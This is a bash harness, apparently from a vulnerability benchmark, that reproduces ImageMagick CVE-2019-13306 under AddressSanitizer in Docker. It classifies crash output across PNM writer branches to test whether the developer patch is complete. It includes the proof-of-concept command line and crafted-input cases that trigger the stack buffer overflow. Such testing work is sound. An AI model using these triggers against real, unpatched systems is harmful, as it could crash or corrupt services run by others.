#!/bin/bash
# wpnm306_run_cases_raw.sh CONTAINER RAWDIR CLASSLOG HOSTINPUT
#
# Run the WritePNMImage case matrix for imagemagick.cve-2019-13306 inside
# CONTAINER (built with the secb build flags, ASan) and keep the FULL
# output of each case (the raw AddressSanitizer report where one appears)
# at RAWDIR/<case>.log, with the derived class line
# "<case> OK|ASAN <buf>|PNMWRITE-INVARIANT line=<n>" in CLASSLOG.  A crash
# is judged by an AddressSanitizer stack-buffer-overflow report in the
# command output, not by exit status.  HOSTINPUT is the host path of the
# crafted P5 input copied to /tmp/pnm_in/pgm_overflow.pgm.
#
# The reported failure (CVE-2019-13306) is the case '3' PPM strncpy
# overflow (coders/pnm.c:1902); the developer patch e92040ea changes only
# the flush off-by-one (+1 to +2) in case '2' and case '3' and does not
# move the write below the check, so the write-before-check overflow
# survives on the same branch and on the sibling branches:
#   p3_*  case '3' PPM ASCII loop (coders/pnm.c:1902, the PoC branch)
#   p2_*  case '2' PGM ASCII loop (coders/pnm.c:1827, sibling branch)
#   p1_*  case '1' PBM ASCII loop (coders/pnm.c:1757, *q++, sibling branch)
#   raw*_logo binary P5/P6 (no ASCII buffer; control)
# p3_poc is this instance's dataset PoC (writes a file named tmp, PNM).
# Topic prefix wpnm306_ is unique to imagemagick.cve-2019-13306.
set -u
C="$1"; RAWDIR="$2"; CLASSLOG="$3"; HOSTIN="$4"
mkdir -p "$RAWDIR"
: > "$CLASSLOG"
docker exec "$C" bash -lc 'mkdir -p /tmp/pnm_in /tmp/pnm_out' >/dev/null 2>&1
docker cp "$HOSTIN" "$C":/tmp/pnm_in/pgm_overflow.pgm >/dev/null 2>&1

run() {
  local name="$1"; shift; shift   # drop the "--"
  local rep raw="$RAWDIR/$name.log"
  rep=$(docker exec -w /src/imagemagick/utilities "$C" bash -lc '
    export ASAN_OPTIONS=abort_on_error=0:exitcode=0:detect_leaks=0
    ./magick "$@" 2>&1
  ' _ "$@")
  printf '%s\n' "$rep" > "$raw"
  if printf '%s' "$rep" | grep -q "PNMWRITE-INVARIANT"; then
    local mk; mk=$(printf '%s' "$rep" | grep -oE "PNMWRITE-INVARIANT line=[0-9]+" | head -1)
    echo "$name ${mk:-PNMWRITE-INVARIANT}" >> "$CLASSLOG"
  elif printf '%s' "$rep" | grep -q "stack-buffer-overflow"; then
    local buf; buf=$(printf '%s' "$rep" | grep -oE "pixels[0-9]*' <== Memory" | head -1 | sed "s/' <== Memory//")
    echo "$name ASAN ${buf:-unknown}" >> "$CLASSLOG"
  else
    echo "$name OK" >> "$CLASSLOG"
  fi
}

# --- case '3' PPM ASCII (the reported branch) ---
run p3_poc     -- -seed 0 -dispose Previous -compress None '(' magick:rose +repage ')' '(' magick:logo -level 64,0%,0.874 ')' -loop 5 /tmp/pnm_out/tmp
run p3_logo16  -- magick:logo -depth 16 -compress none ppm:/tmp/pnm_out/p3_logo.ppm
run p3_wizard16 -- magick:wizard -depth 16 -compress none ppm:/tmp/pnm_out/p3_wizard.ppm
run p3_rose16  -- magick:rose -depth 16 -compress none ppm:/tmp/pnm_out/p3_rose.ppm
run p3_tiny    -- -size 4x4 xc:red -depth 16 -compress none ppm:/tmp/pnm_out/p3_tiny.ppm

# --- case '2' PGM ASCII (sibling branch) ---
run p2_crafted -- /tmp/pnm_in/pgm_overflow.pgm -depth 16 -compress none pgm:/tmp/pnm_out/p2_crafted.pgm
run p2_logo16  -- magick:logo -colorspace Gray -depth 16 -compress none pgm:/tmp/pnm_out/p2_logo.pgm
run p2_rose16  -- magick:rose -colorspace Gray -depth 16 -compress none pgm:/tmp/pnm_out/p2_rose.pgm
run p2_tiny    -- -size 4x4 xc:gray50 -depth 16 -compress none pgm:/tmp/pnm_out/p2_tiny.pgm

# --- case '1' PBM ASCII (sibling branch, *q++ not strncpy, untouched by dev) ---
run p1_1024     -- -size 1024x1 xc:white -compress None pbm:/tmp/pnm_out/p1_1024.pbm
run p1_1023     -- -size 1023x1 xc:white -compress None pbm:/tmp/pnm_out/p1_1023.pbm
run p1_logo1200 -- magick:logo -resize 1200x -compress None pbm:/tmp/pnm_out/p1_logo1200.pbm
run p1_logo     -- magick:logo -compress none pbm:/tmp/pnm_out/p1_logo.pbm

# --- controls: binary branches of the same switch (no ASCII buffer) ---
run raw6_logo -- magick:logo ppm:/tmp/pnm_out/raw6_logo.ppm
run raw5_logo -- magick:logo -colorspace Gray pgm:/tmp/pnm_out/raw5_logo.pgm
